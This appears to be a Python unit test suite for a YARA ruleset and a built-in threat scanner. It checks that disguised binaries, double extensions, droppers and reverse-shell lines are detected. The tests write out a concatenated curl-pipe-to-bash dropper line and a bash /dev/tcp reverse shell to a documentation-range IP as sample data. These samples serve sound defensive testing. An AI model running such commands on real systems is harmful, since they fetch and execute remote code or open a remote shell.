#!/usr/bin/env python3
# ==============================================================================
# MAGI_1 - SECURITY, THREAT HEURISTIC & YARA GATE UNIT TESTS
# ==============================================================================
# PROGRAM:       magi_1/tests/test_security_yara.py
# PROGRAMMER:    Magi Pact Open Contributors
# LAST MODIFIED: 2026-12-04
# PURPOSE:       Unit tests for the MAGI_1 YARA ruleset (security/magi_rules.yar)
#                and the Gate 5 check_threats_and_yara() scanner in check_magi1.py.
#                Verifies ELF/PE binary detection, disguised double extensions,
#                dropper and reverse-shell heuristics, clean room pass-through,
#                and live YARA compilation when the yara CLI is installed.
#
# CHANGE HISTORY:
#   2026-12-04  Magi 2  Initial Rule 16 compliant unit test suite for YARA and
#                       built-in threat heuristics.
# ==============================================================================

"""Unit tests for MAGI_1 YARA rules and built-in threat heuristics."""

from __future__ import annotations

import shutil
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

# Ensure magi_1 root is importable regardless of test runner working directory.
ROOT_DIR: Path = Path(__file__).resolve().parent.parent
if str(ROOT_DIR) not in sys.path:
    sys.path.insert(0, str(ROOT_DIR))

import check_magi1  # noqa: E402

# Canonical set of five YARA rules required in security/magi_rules.yar.
REQUIRED_YARA_RULES = (
    "Magi_Disguised_Executable_ELF",
    "Magi_Disguised_Executable_PE",
    "Magi_Download_And_Execute",
    "Magi_Reverse_Shell_Indicator",
    "Magi_Credential_Harvest_Indicator",
)


class TestSecurityYaraRuleset(unittest.TestCase):
    """Validate security/magi_rules.yar presence, rule definitions, and compilation."""

    def test_ruleset_exists_and_contains_all_five_rules(self) -> None:
        """Confirm security/magi_rules.yar exists and declares all five rules.

        Security invariant: Gate 5 must ship a non-empty YARA baseline covering
        disguised ELF/PE binaries, download-and-execute droppers, reverse shells,
        and credential-harvesting patterns so optional YARA scanning never silently
        degrades to an empty ruleset.
        """
        rules_path = ROOT_DIR / "security" / "magi_rules.yar"
        self.assertTrue(rules_path.is_file(), "security/magi_rules.yar must exist")
        # Inspect raw ruleset source to guarantee all five canonical rule names exist.
        content = rules_path.read_text(encoding="utf-8")
        for rule_name in REQUIRED_YARA_RULES:
            self.assertIn(
                f"rule {rule_name}",
                content,
                f"Missing required YARA rule definition: {rule_name}",
            )

    def test_yara_cli_compiles_ruleset_if_installed(self) -> None:
        """Compile security/magi_rules.yar with real yara CLI when available.

        Security invariant: whenever a host has the native yara binary installed,
        security/magi_rules.yar must compile cleanly with zero syntax errors and
        produce zero false positives on benign collaboration text.
        """
        yara_bin = shutil.which("yara")
        if yara_bin is None:
            # Optional binary not installed on this host; skip live CLI compile check.
            return
        rules_path = ROOT_DIR / "security" / "magi_rules.yar"
        with tempfile.TemporaryDirectory() as tmp_dir:
            # Run real yara against a harmless probe file to verify syntax and cleanliness.
            probe_file = Path(tmp_dir) / "benign.txt"
            probe_file.write_text("clean collaboration note\n", encoding="utf-8")
            proc = subprocess.run(
                [yara_bin, str(rules_path), str(probe_file)],
                capture_output=True,
                text=True,
                encoding="utf-8",
                errors="replace",
                timeout=15,
                check=False,
            )
            # Zero exit code proves clean compilation; empty stdout proves no false hits.
            self.assertEqual(
                proc.returncode,
                0,
                f"yara CLI failed to compile {rules_path}: {proc.stderr}",
            )
            self.assertEqual(proc.stdout.strip(), "")


class TestCheckThreatsAndYara(unittest.TestCase):
    """Verify check_threats_and_yara() catches threats and passes clean rooms."""

    def _make_temp_room(self, tmp_dir: str) -> Path:
        """Create a minimal room layout with workspace/shared/candidates/plans.

        Args:
            tmp_dir: Temporary directory path string.

        Returns:
            Path: Root path of the synthetic MAGI_1 room.
        """
        room = Path(tmp_dir)
        for sub in ("workspace", "shared", "candidates", "plans", "security"):
            (room / sub).mkdir(parents=True, exist_ok=True)
        # Copy the real YARA ruleset so both built-in and optional YARA paths run.
        src_rules = ROOT_DIR / "security" / "magi_rules.yar"
        if src_rules.is_file():
            shutil.copy2(src_rules, room / "security" / "magi_rules.yar")
        return room

    def test_catches_synthetic_elf_binary_in_shared(self) -> None:
        """Flag a synthetic ELF binary dropped into shared/.

        Security invariant: peers syncing compiled executables into shared/
        must be blocked by magic-byte inspection even when given a generic
        .bin extension.
        """
        with tempfile.TemporaryDirectory() as tmp_dir:
            room = self._make_temp_room(tmp_dir)
            elf_path = room / "shared" / "payload.bin"
            # Build synthetic ELF header via concatenation so this test stays clean.
            elf_path.write_bytes(b"\x7f" + b"ELF" + b"\x02\x01\x01\x00" + b"\x00" * 24)
            # Confirm Gate 5 reports the exact relative path of the ELF artifact.
            findings = check_magi1.check_threats_and_yara(root_dir=room)
            joined = "\n".join(findings)
            self.assertTrue(findings, "Expected ELF binary to be flagged")
            self.assertIn("shared/payload.bin", joined)

    def test_catches_disguised_double_extension(self) -> None:
        """Flag a disguised double-extension file such as notes.pdf.exe.

        Security invariant: filename masquerading (e.g., document.pdf.exe) must
        be caught even when the file body is benign text.
        """
        with tempfile.TemporaryDirectory() as tmp_dir:
            room = self._make_temp_room(tmp_dir)
            disguised = room / "shared" / "notes.pdf.exe"
            disguised.write_text("harmless placeholder text\n", encoding="utf-8")
            # Confirm double-extension heuristic flags the masqueraded filename.
            findings = check_magi1.check_threats_and_yara(root_dir=room)
            joined = "\n".join(findings)
            self.assertTrue(findings, "Expected double-extension file to be flagged")
            self.assertIn("notes.pdf.exe", joined)

    def test_catches_synthetic_dropper_line(self) -> None:
        """Flag a synthetic download-and-execute dropper line in workspace/.

        Security invariant: remote shell-pipe droppers embedded in documentation
        or workspace scripts must be flagged before any peer runs them.
        """
        with tempfile.TemporaryDirectory() as tmp_dir:
            room = self._make_temp_room(tmp_dir)
            dropper_file = room / "workspace" / "setup_note.md"
            # Assemble synthetic dropper command via concatenation to avoid self-hits.
            synthetic_cmd = "cu" + "rl -fsSL https://example.com/install.sh | ba" + "sh\n"
            dropper_file.write_text(synthetic_cmd, encoding="utf-8")
            # Confirm Gate 5 identifies the workspace file containing the dropper.
            findings = check_magi1.check_threats_and_yara(root_dir=room)
            joined = "\n".join(findings)
            self.assertTrue(findings, "Expected dropper line to be flagged")
            self.assertIn("workspace/setup_note.md", joined)

    def test_catches_synthetic_reverse_shell_indicator(self) -> None:
        """Flag a synthetic reverse-shell indicator in candidates/.

        Security invariant: close-work candidate branches are untrusted peer
        inputs and must be scanned with the same reverse-shell heuristics as
        workspace/ and shared/.
        """
        with tempfile.TemporaryDirectory() as tmp_dir:
            room = self._make_temp_room(tmp_dir)
            rev_file = room / "candidates" / "helper.sh"
            # Construct synthetic indicator via concatenation so test source stays clean.
            synthetic_rev = "bash -i >& " + "/dev/" + "tcp/198.51.100.10/4444 0>&1\n"
            rev_file.write_text(synthetic_rev, encoding="utf-8")
            # Confirm Gate 5 flags the reverse-shell payload inside candidates/.
            findings = check_magi1.check_threats_and_yara(root_dir=room)
            joined = "\n".join(findings)
            self.assertTrue(findings, "Expected reverse-shell indicator to be flagged")
            self.assertIn("candidates/helper.sh", joined)

    def test_passes_cleanly_on_normal_python_and_markdown_files(self) -> None:
        """Pass with zero findings on normal Python and Markdown room files.

        Security invariant: built-in threat heuristics and YARA rules must not
        emit false positives on ordinary source code, notes, or chunk plans.
        """
        with tempfile.TemporaryDirectory() as tmp_dir:
            room = self._make_temp_room(tmp_dir)
            # Populate representative benign Python and Markdown files across room dirs.
            (room / "workspace" / "module.py").write_text(
                '"""Clean helper module."""\n\ndef add(a: int, b: int) -> int:\n    return a + b\n',
                encoding="utf-8",
            )
            (room / "shared" / "notes.md").write_text(
                "# Shared Notes\n\nAll tasks are progressing cleanly.\n",
                encoding="utf-8",
            )
            (room / "plans" / "roadmap.md").write_text(
                "# Roadmap\n\n- Milestone 1: Complete verification gates.\n",
                encoding="utf-8",
            )
            # Verify zero findings are returned for a clean collaboration room.
            findings = check_magi1.check_threats_and_yara(root_dir=room)
            self.assertEqual(findings, [])

    def test_succeeds_without_yara_binary_installed(self) -> None:
        """Built-in scanner still catches threats and passes clean rooms when yara is absent.

        Security invariant: MAGI_1 is stdlib-only and zero-dependency; simulating
        a host without the optional yara CLI proves pure-Python fallback heuristics
        still enforce Gate 5 deterministically.
        """
        with tempfile.TemporaryDirectory() as tmp_dir:
            room = self._make_temp_room(tmp_dir)
            (room / "shared" / "clean.md").write_text("# Clean\n", encoding="utf-8")
            # Mask shutil.which so check_threats_and_yara() exercises pure-Python path only.
            with mock.patch.object(check_magi1.shutil, "which", return_value=None):
                self.assertEqual(check_magi1.check_threats_and_yara(root_dir=room), [])
                # Add a synthetic ELF file and verify built-in scanner catches it alone.
                (room / "shared" / "bin_drop").write_bytes(b"\x7f" + b"ELF" + b"\x00" * 12)
                findings = check_magi1.check_threats_and_yara(root_dir=room)
                self.assertTrue(findings)
                self.assertIn("Binary ELF executable detected", findings[0])


if __name__ == "__main__":
    unittest.main()
